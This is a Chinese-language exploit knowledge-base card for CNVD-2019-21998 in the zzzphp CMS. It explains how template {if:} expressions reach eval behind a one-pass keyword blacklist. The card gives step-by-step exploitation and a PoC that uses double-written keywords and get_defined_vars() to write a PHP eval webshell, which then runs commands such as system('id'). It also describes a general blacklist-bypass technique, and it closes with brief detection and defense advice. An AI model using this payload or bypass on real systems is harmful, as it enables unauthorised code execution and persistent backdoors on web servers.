---
id: web-php-rce-zzzphp-iflabel-eval-danger-key-doublewrite-getdefinedvars
title: zzzphp 模板 {if:} 标签 eval 代码执行：danger_key 单次替换双写还原 + get_defined_vars 绕过写 Webshell（CNVD-2019-21998）
type: scenario
domain: web
path: web/php/rce
technique: zzzphp-template-iflabel-eval-danger-key-bypass
tags:
- php
- zzzphp
- cms
- template-injection
- eval
- blacklist-bypass
- doublewrite
- webshell
severity: high
confidence: medium
status: verified
created: '2026-12-14'
updated: '2026-12-15'
verification:
  verified_by: V1280
  verified_at: '2026-12-15T01:28:27+08:00'
  notes: 已对照原文核对：index.php→inc/zzz_client.php→ParserTemplate::parserCommom→parserIfLabel 的 {if:} 正则取表达式后 @eval('if('.$ifstr.')...') 与原文一致；danger_key 为 str_ireplace 单趟非递归替换（双写 pphphp/evevalal/_PPOSTOST/ggetet_defined_vars 经 str_replace('*','') 还原）与原文 exp 一致；原文未标受影响版本未设 affected_versions；dedup_review 对 admin-template-assert（无 danger_key 过滤）与 search-keys-backtick-hex2bin（前台 keys 入口）的差异成立；未验证点：file_put_contents 相对路径落点依赖 PHP cwd（原文称生成 /search/Y4er.php 无回显佐证），PoC 未执行
url: /docs/web/php/rce/web-php-rce-zzzphp-iflabel-eval-danger-key-doublewrite-getdefinedvars/
draft: false
kb_aliases:
- zzzphp 模板 if 标签 RCE
- zzzphp parserIfLabel eval
- danger_key 双写绕过
- str_ireplace 单次替换绕过
- get_defined_vars 绕过 $ 过滤
- CNVD-2019-21998
---

## 一句话结论

zzzphp 的 `ParserTemplate::parserIfLabel()` 用正则截取 `{if:表达式}...{end if}` 中的表达式，经 `danger_key()` 以 `str_ireplace` 做**单次**关键字替换后直接拼进 `@eval('if(' . $ifstr . '){...}')`；由于 `str_ireplace` 只替换一次、替换结果是 `*`，攻击者在表达式里用 `str_replace('*','',...)` 把被替换的 `php`/`eval`/`post`/`get` 双写还原（如 `pphphp`、`evevalal`、`_PPOSTOST`、`ggetet_defined_vars`），`$` 被过滤则改用 `get_defined_vars()[_POST][1]` 取超全局变量；登录后台在「模板管理」修改 `search.html` 插入 `{if:1)file_put_contents(str_replace('*','','Y4er.pphphp'),str_replace('*','','<?pphphp evevalal(ggetet_defined_vars()[_PPOSTOST][1]);'));//}{end if}`，访问 `/search/` 触发模板解析即在同目录写出 `Y4er.php` 一句话木马。

## 原理

- **入口与模板关联**：`index.php` 引入 `inc/zzz_client.php`，其第 56 行 `require 'zzz_template.php'` 后调用 `getlocation()` 按 URL 选择模板（`case 'search': $tplfile = TPL_DIR . 'search.html';`），第 157 行 `$parser = new ParserTemplate(); $zcontent = $parser->parserCommom($zcontent);` 进入模板解析。`parserCommom()` 依次调用 `parserIfLabel()` 等多个标签解析函数。
- **sink 在 eval**：`parserIfLabel()` 正则 `/\{if:([\s\S]+?)}([\s\S]*?){end\s+if}/` 取 `$ifstr = $matches[1][$i]`，`$ifstr = danger_key($ifstr)` 后再做 `=`→`==`、`<>`→`!=`、`or`→`||`、`and`→`&&`、`mod`→`%` 的字符串替换，最后 `@eval('if(' . $ifstr . '){$flag="if";}else{$flag="else";}')`。模板文件内容（含 `{if:...}`）参与 eval，模板可控即代码可控。
- **danger_key 的黑名单与单次替换缺陷**：`inc/zzz_main.php` 中 `danger_key($s,$len=255)` 定义 `$danger=array('php','preg','server','chr','decode','html','md5','post','get','cookie','session','sql','del','encrypt','upload','db','$','system','exec','shell','popen','eval')`，随后 `$s = str_ireplace($danger,"*",$s)`。`str_ireplace` 对每个关键字在输入中**只替换一次**且替换为 `*`，不做递归复检。
- **双写 + 运行时还原**：因为过滤后的字符串会被当 PHP 代码 eval，攻击者可以在表达式里写 `str_replace('*','', '...')`，并在被还原的字符串里双写关键字：`pphphp` 经 `str_ireplace('php','*')` 变成 `p*hp`（首次命中后不再处理），`str_replace('*','')` 后还原 `php`；`evevalal`→`ev*al`→`eval`；`_PPOSTOST`→`_P*OST`→`_POST`；`ggetet_defined_vars`→`g*et_defined_vars`（命中 `get`）→`get_defined_vars`。过滤后的字符串只含 `*`，仍能通过 eval 语法并被运行时还原出原关键字。
- **`$` 被过滤的替代**：`$` 在 `$danger` 数组里，无法双写；`get_defined_vars()` 返回当前作用域所有已定义变量（含 `_POST` 等超全局变量），于是用 `get_defined_vars()[_POST][1]` 访问 `$_POST[1]`，整段表达式不出现 `$`。而 `get_defined_vars` 本身含 `get` 关键字，需在上面双写。
- **闭合 if 语句**：`$ifstr` 直接拼在 `if(` 后，payload 用 `1)` 闭合条件，`//` 注释掉 eval 串里随后拼接的 `){$flag=...}else{...}`，使 `file_put_contents(...)` 作为 if 的语句体执行。
- **写 Webshell**：`file_put_contents(str_replace('*','','Y4er.pphphp'), str_replace('*','','<?pphphp evevalal(ggetet_defined_vars()[_PPOSTOST][1]);'))` 还原后写入 `Y4er.php`，内容为 `<?php eval(get_defined_vars()[_POST][1]);`，访问 `http://target/search/Y4er.php` 并 POST 参数 `1=<php代码>` 即执行任意 PHP。

## 触发条件

- 目标为存在该 `parserIfLabel` eval 与 `danger_key` 过滤的 zzzphp 版本（原文关联 CNVD-2019-21998，未标注具体版本号）；
- 已取得后台权限，可通过「模板管理」编辑并保存 `search.html` 等会被前台渲染的模板；
- 模板目录可写、`/search/` 路由可访问并触发对应模板解析；
- `file_put_contents` 未被 `disable_functions` 禁用；PHP 版本把未加引号的 `_POST` 当作字符串常量（PHP 7.x 的 notice 行为，PHP 8 会抛 Error，需改用带引号的写法）。

## 利用步骤

1. 登录后台，进入「模板管理」编辑 `search.html`（前台 `/search/` 使用的模板）。
2. 在模板中加入一行 if 标签 payload 并保存：
   `{if:1)file_put_contents(str_replace('*','','Y4er.pphphp'),str_replace('*','','<?pphphp evevalal(ggetet_defined_vars()[_PPOSTOST][1]);'));//}{end if}`
3. 访问 `http://target/search/` 触发 `parserIfLabel()` 的 eval，`/search/Y4er.php` 被写入。
4. 访问 `http://target/search/Y4er.php`，POST 参数 `1` 传 PHP 代码（如 `1=phpinfo();` 或 `1=system('id');`）执行。
5. 清理模板改动与写出的文件。

## PoC

```text
# 后台 - 模板管理 - 修改 search.html，添加一行：
{if:1)file_put_contents(str_replace('*','','Y4er.pphphp'),str_replace('*','','<?pphphp evevalal(ggetet_defined_vars()[_PPOSTOST][1]);'));//}{end if}

# 过滤（str_ireplace 单次）后进入 eval 的 $ifstr 等价于：
if(1)file_put_contents(str_replace('*','','Y4er.p*hp'),str_replace('*','','<?p*hp ev*al(g*et_defined_vars()[_P*OST][1]);'));//){$flag="if";}else{$flag="else";}
# 运行时还原后写入 /search/Y4er.php：<?php eval(get_defined_vars()[_POST][1]);

# 访问 http://target/search/ 触发；再向 /search/Y4er.php POST:
1=phpinfo();
```

说明：payload 为原文给出的结构；原文未附图/回显，未在本机验证。

## 变体与关联

- 同 CMS 后台模板编辑 `{if:}` eval：[[web-php-rce-zzzcms-admin-template-assert-webshell]]（直接写 `{if:assert($_POST[x])}`，不涉及 danger_key 绕过；依赖 `zend.assertions` 与 PHP 7.x，且 `$_POST` 会被本卡的 danger_key 过滤，两者版本/过滤环境与 PoC 不同）。
- 同 danger_key + `{if:}` sink 的前台入口：[[web-php-rce-zzzcms-search-keys-backtick-hex2bin-bypass]]（ZzzCMS 1.8.4 前台 `keys` 参数；绕过用反引号命令执行与 `hex2bin/dechex` 构造函数名，入口与 payload 不同）、[[web-php-rce-zzzcms-search-keys-array-map-template-probe]]（1.7.5 探测）。
- 通用变体：凡「单次 str_ireplace/str_replace 黑名单 → 拼进 eval」都可用「双写关键字 + 运行时 str_replace('*','',...) 还原」；`$` 被禁时用 `get_defined_vars()`；`get`/`post` 被禁时照样双写。也可用 `<?php ... ?>` 直接落盘作为替代。
- 边界：`disable_functions` 禁用 `file_put_contents`；模板目录只读；后台无模板编辑权；PHP 8 下 `_POST` 裸常量报错（需在 payload 单引号串里写 `'_POST'`）。

## 检测与防御

- 检测：模板文件中出现 `{if:`、`str_replace('*'`、`pphphp`/`evevalal`/`_PPOSTOST`/`ggetet_defined_vars` 等双写特征；`/search/` 等目录出现新 `.php` 文件；模板文件与模板缓存的非发布时段写入。
- 防御：模板表达式不要直接 eval，改为 AST/白名单求值或干脆禁用 if 标签中的函数调用；后台模板编辑加审计、二次确认与权限限制；`disable_functions` 禁用 `file_put_contents/system/exec/popen` 等；对模板内容做归一化后的语义检测（不只字面黑名单）。
- 修复：原文建议用 `preg_replace` 过滤关键字代替 `str_ireplace()` 并严格控制用户输入（治标；根治应移除 eval）。
